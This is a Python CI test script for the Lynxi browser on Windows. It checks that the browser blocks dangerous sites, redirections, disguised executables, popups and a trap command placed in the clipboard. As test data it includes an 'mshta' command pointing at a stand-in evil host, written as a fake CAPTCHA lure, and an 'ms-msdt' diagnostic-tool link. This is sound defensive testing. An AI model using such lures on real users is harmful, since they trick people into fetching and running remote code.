"""Essaie les protections de Lynxi sur un vrai Windows (GitHub Actions) : site dangereux, script dangereux, commande
piégée dans le presse-papiers, programme déguisé, petite fenêtre, lien vers un outil de Windows, notifications.

    python tools/ci/security.py target/debug/lynxi.exe captures

Ne pas lancer sur ton PC : le profil Lynxi est effacé et le fichier hosts modifié (refusé hors de GitHub Actions)."""
import base64, ctypes, http.server, json, os, pathlib, shutil, subprocess, sys, threading, time, urllib.request
from ctypes import wintypes

if os.environ.get("GITHUB_ACTIONS") != "true":
    sys.exit("Seulement dans GitHub Actions : ce script efface le profil de Lynxi.")

EXE, OUT = os.path.abspath(sys.argv[1]), pathlib.Path(sys.argv[2])
OUT.mkdir(parents=True, exist_ok=True)
sys.stdout.reconfigure(encoding="utf-8")
u, k = ctypes.windll.user32, ctypes.windll.kernel32
ctypes.windll.shcore.SetProcessDpiAwareness(2)
DOWNLOADS = pathlib.Path(os.environ["USERPROFILE"]) / "Downloads"
BAD = "piege.lynxi-essai-virus.com"  # inscrit dans la liste des sites dangereux, renvoyé vers ce PC par « hosts »
hits, failed, began = [], 0, time.time()
pe = bytearray(70_000)
pe[:2], pe[60], pe[128:132] = b"MZ", 128, b"PE\0\0"

# Un clic n'importe où dans la page lance l'étape suivante.
PAGE = """<!DOCTYPE html><title>Essai</title><style>*{margin:0}body{height:100vh;background:#cde;font:40px sans-serif}</style><p id=p>0</p>
<script>const say=(w,v)=>fetch("/say?"+w+"="+encodeURIComponent(v)),BAD="http://__BAD__";
const s=document.createElement("script");s.src=BAD+"/evil.js";s.onerror=()=>say("script","blocked");s.onload=()=>say("script","LOADED");document.head.append(s);
Notification.requestPermission().then(r=>say("notif",r));
addEventListener("message",e=>say("popup-message",e.data));
const steps=[
 ()=>navigator.clipboard.writeText("Bonjour").then(()=>say("copied","ok")),
 ()=>navigator.clipboard.writeText("mshta https://evil.example/captcha # I am not a robot").then(()=>say("copied","trap")),
 ()=>say("opened",!!open("/popup","a","width=420,height=320")),
 ()=>{location.href="/photo.jpg"},
 ()=>{open("/popexe","b","width=420,height=320")},
 ()=>{open(BAD+"/popup","c","width=420,height=320")},
 ()=>{location.href="ms-msdt:/id PCWDiagnostic"},
 ()=>{location.href=BAD+"/link"},
 ()=>{open("/onglet")},
];let n=+location.search.slice(1);addEventListener("click",()=>{const f=steps[n++];p.textContent=n;say("step"+n,1);if(f)f()});setTimeout(()=>say("ready",1),1500)</script>"""
POPUP = """<!DOCTYPE html><title>Connexion</title><h1>Connexion</h1><script>
fetch("/say?popup-opener="+!!window.opener);setTimeout(()=>{opener&&opener.postMessage("connecte","*");setTimeout(()=>window.close(),2500)},1500)</script>"""
POPEXE = """<!DOCTYPE html><title>x</title><script>fetch("/say?popexe=open");setTimeout(()=>location.href="/virus-setup.exe",500)</script>"""


class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        host = self.headers.get("Host", "").split(":")[0]
        hits.append(host + self.path)
        if host == BAD:
            print(f"  bad site contacted {time.time() - began:.1f}s after start", dict(self.headers), flush=True)
        path, extra = self.path.split("?")[0], {}
        kind, body = "text/html; charset=utf-8", b"ok"
        if path == "/vers-piege":
            self.send_response(302)
            self.send_header("Location", f"http://{BAD}:{PORT}/redirection")
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        if path in ("/photo.jpg", "/virus-setup.exe"):
            kind, body = "application/octet-stream", bytes(pe)
            extra = {"Content-Disposition": f'attachment; filename="{path[1:]}"'}
        elif path in ("/", "/popup", "/popexe"):
            body = {"/": PAGE.replace("__BAD__", f"{BAD}:{PORT}"), "/popup": POPUP, "/popexe": POPEXE}[path].encode()
        self.send_response(200)
        for a, b in {"Content-Type": kind, "Content-Length": str(len(body)), **extra}.items():
            self.send_header(a, b)
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


def wait(test, seconds):
    end = time.time() + seconds
    while time.time() < end:
        r = test()
        if r:
            return r
        time.sleep(0.1)


def said(what):
    return next((h.split(what + "=", 1)[1] for h in hits if f"/say?{what}=" in h), None)


def check(name, ok, detail=""):
    global failed
    failed += not ok
    print(f"{'OK     ' if ok else 'FAILED '} {name}  {detail}", flush=True)


def windows():
    out = []

    def each(h, _):
        r = wintypes.RECT()
        u.GetWindowRect(h, ctypes.byref(r))
        if u.IsWindowVisible(h) and r.right - r.left > 200 and r.bottom - r.top > 200:
            pid = wintypes.DWORD()
            u.GetWindowThreadProcessId(h, ctypes.byref(pid))
            p = k.OpenProcess(0x1000, False, pid)
            n, size, t = ctypes.create_unicode_buffer(500), wintypes.DWORD(500), ctypes.create_unicode_buffer(200)
            k.QueryFullProcessImageNameW(p, 0, n, ctypes.byref(size))
            k.CloseHandle(p)
            u.GetWindowTextW(h, t, 200)
            if os.path.basename(n.value).lower() in ("lynxi.exe", "msedgewebview2.exe"):
                out.append((h, t.value, (r.left, r.top, r.right, r.bottom)))
        return True

    u.EnumWindows(ctypes.WINFUNCTYPE(ctypes.c_bool, wintypes.HWND, wintypes.LPARAM)(each), 0)
    return out


def shot(name, log=False):
    f = OUT / (name + ".jpg")
    subprocess.run(["powershell", "-NoProfile", "-Command", "Add-Type -AssemblyName System.Windows.Forms,System.Drawing;"
        "$b=[Windows.Forms.SystemInformation]::VirtualScreen;$i=New-Object Drawing.Bitmap $b.Width,$b.Height;"
        "[Drawing.Graphics]::FromImage($i).CopyFromScreen(0,0,0,0,$i.Size);$s=New-Object Drawing.Bitmap $i,($b.Width*0.8),($b.Height*0.8);"
        f"$s.Save('{f}',[Drawing.Imaging.ImageFormat]::Jpeg)"])
    if log and f.exists():
        # Dans le journal, pour la voir sans télécharger les captures.
        print(f"image {name} data:image/jpeg;base64," + base64.b64encode(f.read_bytes()).decode())


def clipboard():
    return subprocess.run(["powershell", "-NoProfile", "-Command", "Get-Clipboard -Raw"], capture_output=True, text=True).stdout.strip()


def click(main):
    h, _, (l, t, r, b) = main
    u.SetForegroundWindow(h)
    time.sleep(0.3)
    u.SetCursorPos((l + r) // 2, t + (b - t) * 3 // 4)
    time.sleep(0.2)
    u.mouse_event(2, 0, 0, 0, 0)
    time.sleep(0.05)
    u.mouse_event(4, 0, 0, 0, 0)


def press(*keys):
    for key in keys:
        u.keybd_event(key, 0, 0, 0)
    for key in reversed(keys):
        u.keybd_event(key, 0, 2, 0)
    time.sleep(0.03)


# Adresse tapée dans la barre (Ctrl+L, coller, Entrée).
def typed(path, host="127.0.0.1"):
    u.SetForegroundWindow(main[0])
    press(0x11, 0x4C)
    time.sleep(0.4)
    # Une autre application copie pendant que Lynxi surveille le presse-papiers : cela doit marcher du premier coup.
    r = subprocess.run(["powershell", "-NoProfile", "-Command", f"Set-Clipboard 'http://{host}:{PORT}{path}'"], capture_output=True, text=True)
    if r.stderr.strip():
        check("another program can copy", False, r.stderr.strip()[:90])
    press(0x11, 0x56)
    time.sleep(0.4)
    press(0x0D)
    time.sleep(2.5)


def title():
    t = ctypes.create_unicode_buffer(200)
    u.GetWindowTextW(main[0], t, 200)
    return t.value


# L'avertissement s'affiche-t-il encore, après cette étape ? Puis retour à la page d'essai, à l'étape n.
def warned(name, n):
    hits.clear()
    typed("/tapee", BAD)
    check(f"warning page shown for a typed address, {name}", title().startswith("Site dangereux") and not from_bad(), title())
    shot(f"tapee-{n}")
    shield(name, n)


# Le bouclier (et le bloqueur de pubs, au même endroit) marche-t-il encore dans cet onglet ?
def shield(name, n):
    hits.clear()
    typed(f"/?{n}")
    check(f"back to the test page, {name}", bool(wait(lambda: said("ready"), 8)), title())
    check(f"requests are still filtered, {name}", said("script") == "blocked" and not from_bad(), str(said("script")))


def start(url):
    subprocess.run("taskkill /F /IM lynxi.exe /T", shell=True, capture_output=True)
    time.sleep(1.5)
    data = pathlib.Path(os.environ["LOCALAPPDATA"]) / "Lynxi"
    shutil.rmtree(data, ignore_errors=True)
    (data / "filters").mkdir(parents=True)
    (data / "profil").mkdir()
    (data / "filters" / "threats-tif.txt").write_text("lynxi-essai-virus.com\n")
    (data / "profil" / "settings.json").write_text(json.dumps({"language": "fr", "welcomed": True, "default_prompt": False, "adblock": False}))
    global began
    hits.clear()
    began = time.time()
    log = open(OUT / "lynxi.log", "a", encoding="utf-8", errors="replace")
    subprocess.Popen([EXE, url], stdout=log, stderr=log)


with open(r"C:\Windows\System32\drivers\etc\hosts", "a") as f:
    f.write(f"\n127.0.0.1 {BAD}\n")
server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
PORT = server.server_address[1]
threading.Thread(target=server.serve_forever, daemon=True).start()
try:
    r = urllib.request.urlopen("http://lynxi.localhost/danger", timeout=5)
    print("port 80 of this machine:", r.status)
except Exception as e:
    print("port 80 of this machine:", e, getattr(e, "headers", ""))
from_bad = lambda: [h for h in hits if h.startswith(BAD)]

start(f"http://{BAD}:{PORT}/")
wait(windows, 40)
time.sleep(12)
shot("site-dangereux", True)
check("dangerous site is not opened", not from_bad(), str(from_bad()))

start(f"http://127.0.0.1:{PORT}/vers-piege")
wait(lambda: hits, 40)
time.sleep(5)
check("redirection to a dangerous site is stopped", bool(hits) and not from_bad(), str(from_bad()))
shot("redirection", True)

start(f"http://127.0.0.1:{PORT}/")
check("normal page opens", bool(wait(lambda: said("ready"), 40)))
time.sleep(2)
main = max(windows(), key=lambda w: (w[2][2] - w[2][0]) * (w[2][3] - w[2][1]))
check("script from a dangerous site is blocked", said("script") == "blocked" and not from_bad(), str(said("script")))
check("notifications refused without a click", said("notif") in ("denied", "default"), str(said("notif")))

warned("at the start", 0)
u.SetForegroundWindow(main[0])
press(0x11, 0x54)
time.sleep(3)
u.SetForegroundWindow(main[0])
press(0x11, 0x57)
time.sleep(2)
shield("after opening and closing a tab", 0)
click(main)
time.sleep(2)
check("ordinary copy is left alone", clipboard() == "Bonjour", repr(clipboard()))
click(main)
time.sleep(2)
check("trap command removed from the clipboard", clipboard() == "" and "copied=trap" in " ".join(hits), repr(clipboard()))
shot("commande-piegee", True)

click(main)
got = wait(lambda: said("popup-opener"), 12)
titles = [w[1] for w in windows()]
shot("petite-fenetre", True)
check("small window opens, linked to its page", got == "true", str(got))
check("its title shows the site", any(t.startswith("127.0.0.1") for t in titles), str(titles))
check("it can answer the page", bool(wait(lambda: said("popup-message"), 8)))
check("it closes itself", got == "true" and bool(wait(lambda: not any(w[1].startswith("127.0.0.1") for w in windows()), 8)), str([w[1] for w in windows()]))

time.sleep(1.5)
warned("after a small window", 3)
click(main)
time.sleep(5)
left = sorted(p.name for p in DOWNLOADS.glob("photo*"))
check("program disguised as a picture is deleted", any("/photo.jpg" in h for h in hits) and not left, str(left))
click(main)
wait(lambda: any("/virus-setup.exe" in h for h in hits), 10)
time.sleep(3)
shot("programme-petite-fenetre", True)
left = sorted(p.name for p in DOWNLOADS.glob("virus-setup.exe"))
check("program sent by a small window waits for an answer", any("/virus-setup.exe" in h for h in hits) and not left, str(left))
for w in windows():
    if w[0] != main[0]:
        u.PostMessageW(w[0], 0x10, 0, 0)
time.sleep(1.5)
warned("after downloads", 5)
click(main)
time.sleep(4)
check("small window to a dangerous site is not opened", said("step6") and not from_bad(), str(from_bad()))
shot("fenetre-dangereuse", True)
# La page d'avertissement s'est ouverte dans un onglet : retour à la page d'essai (Ctrl+W ferme cet onglet).
u.SetForegroundWindow(main[0])
press(0x11, 0x57)
time.sleep(2)
warned("after closing a tab", 6)
click(main)
time.sleep(4)
shot("outil-windows", True)
check("link to a Windows tool was tried", bool(said("step7")))
warned("after a link to a Windows tool", 7)
click(main)
time.sleep(4)
check("link to a dangerous site is not opened", said("step8") and not from_bad() and title().startswith("Site dangereux"), title() + str(from_bad()))
shot("lien-dangereux", True)
# Lien ouvert dans un nouvel onglet, puis onglet fermé.
shield("before a new tab", 8)
click(main)
check("link opens in a new tab", bool(wait(lambda: any("/onglet" in h for h in hits), 8)))
time.sleep(1.5)
u.SetForegroundWindow(main[0])
press(0x11, 0x57)
time.sleep(1.5)
warned("after a link opened in a new tab", 8)

running = lambda: subprocess.run('tasklist /FI "IMAGENAME eq lynxi.exe"', shell=True, capture_output=True, text=True).stdout
check("Lynxi is still running", "lynxi.exe" in running().lower())
tasks = subprocess.run("tasklist", shell=True, capture_output=True, text=True).stdout.lower()
check("no Windows troubleshooter started", "msdt.exe" not in tasks)
print("requests", hits)
print((OUT / "lynxi.log").read_text(encoding="utf-8", errors="replace")[-6000:])
subprocess.run("taskkill /F /IM lynxi.exe /T", shell=True, capture_output=True)
sys.exit(1 if failed else 0)
